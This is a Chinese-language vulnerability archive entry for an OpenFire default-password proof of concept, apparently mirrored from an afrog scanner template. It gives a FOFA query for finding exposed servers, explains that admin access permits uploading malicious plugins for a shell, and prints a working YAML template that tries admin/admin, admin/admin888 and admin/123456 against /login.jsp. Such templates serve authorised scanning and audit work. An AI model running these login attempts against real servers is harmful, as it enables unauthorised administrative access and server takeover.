---
title: 'openfire-default-password: OpenFire 默认账号密码'
cve: ''
severity: 高危
type: ''
vendor: igniterealtime
product: OpenFire
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/openfire-default-password.yaml
biupoc_url: https://poc.biu.life/ti/MIETGt07BFPGxXcIj3iaRIU0NyFwoC7uptP-tiCPrPfoiBbl_mhlGs9Q6xMhCCRcIr84dVQKCrmv6jIMsGmTJ9TSciln_uxCr-mUr2Q
references:
- https://developer.aliyun.com/article/441619
- https://blog.csdn.net/vcwanglailing/article/details/72494439
- https://discourse.igniterealtime.org/t/openfire-admin-user-not-working-with-default-password/61927
- https://www.cnblogs.com/marshwinter/p/13256425.html
- https://discourse.igniterealtime.org/t/what-is-the-default-username-and-password-for-admin-console/51912
- https://xieshaohu.wordpress.com/2009/09/24/how-to-reset-admin-password-in-openfire/
- https://www.cnblogs.com/maxinliang/p/3581328.html
- https://download.igniterealtime.org/openfire/docs/latest/documentation/one-time-access-token-guide.html
- https://www.cnblogs.com/endv/p/6228055.html
- https://blog.csdn.net/jinzhencs/article/details/50456333
- https://serverfault.com/questions/29529/openfire-installation-issue-cant-login-to-admin-panel
- https://wiki.archlinux.org/title/Openfire
---

# openfire-default-password: OpenFire 默认账号密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MIETGt07BFPGxXcIj3iaRIU0NyFwoC7uptP-tiCPrPfoiBbl_mhlGs9Q6xMhCCRcIr84dVQKCrmv6jIMsGmTJ9TSciln_uxCr-mUr2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenFire
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

openfire是基于XMPP协议的即时通讯框架，提供插件扩展，像Spark 一样易于部署。openfire允许后台上传未经校验的恶意插件，可导致直接getshell和控制服务器。fofa: app="OpenFire"

## PoC

```yaml
id: openfire-default-password

info:
  name: OpenFire 默认账号密码
  author: gu
  severity: high
  verified: true
  description: |
    openfire是基于XMPP协议的即时通讯框架，提供插件扩展，像Spark 一样易于部署。openfire允许后台上传未经校验的恶意插件，可导致直接getshell和控制服务器。
    fofa: app="OpenFire"
  reference:
    - https://mp.weixin.qq.com/s/PGaCY-GbWyx8z2nLErNlUg
  tags: openfire
  created: 2023/07/24

set:
  hosturl: request.url.scheme+"://"+request.url.host
  randcsrf: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /login.jsp
      headers:
        cookie: JSESSIONID=; csrf={{randcsrf}}
      body: url=%2Findex.jsp&login=true&csrf={{randcsrf}}&username=admin&password=admin
    expression: response.status == 302 && response.headers["location"].contains(hosturl+"/index.jsp")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "admin"
  r1:
    request:
      method: POST
      path: /login.jsp
      headers:
        cookie: JSESSIONID=; csrf={{randcsrf}}
      body: url=%2Findex.jsp&login=true&csrf={{randcsrf}}&username=admin&password=admin888
    expression: response.status == 302 && response.headers["location"].contains(hosturl+"/index.jsp")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "admin888"
  r2:
    request:
      method: POST
      path: /login.jsp
      headers:
        cookie: JSESSIONID=; csrf={{randcsrf}}
      body: url=%2Findex.jsp&login=true&csrf={{randcsrf}}&username=admin&password=123456
    expression: response.status == 302 && response.headers["location"].contains(hosturl+"/index.jsp")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "123456"
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_openfire-default-password-openfire-默认账号密码.yaml`](../../pocs/2025/2025_openfire-default-password-openfire-默认账号密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/openfire-default-password.yaml
- https://developer.aliyun.com/article/441619
- https://blog.csdn.net/vcwanglailing/article/details/72494439
- https://discourse.igniterealtime.org/t/openfire-admin-user-not-working-with-default-password/61927
- https://www.cnblogs.com/marshwinter/p/13256425.html
- https://discourse.igniterealtime.org/t/what-is-the-default-username-and-password-for-admin-console/51912
- https://xieshaohu.wordpress.com/2009/09/24/how-to-reset-admin-password-in-openfire/
- https://www.cnblogs.com/maxinliang/p/3581328.html
- https://download.igniterealtime.org/openfire/docs/latest/documentation/one-time-access-token-guide.html
- https://www.cnblogs.com/endv/p/6228055.html
- https://blog.csdn.net/jinzhencs/article/details/50456333
- https://serverfault.com/questions/29529/openfire-installation-issue-cant-login-to-admin-panel
- https://wiki.archlinux.org/title/Openfire
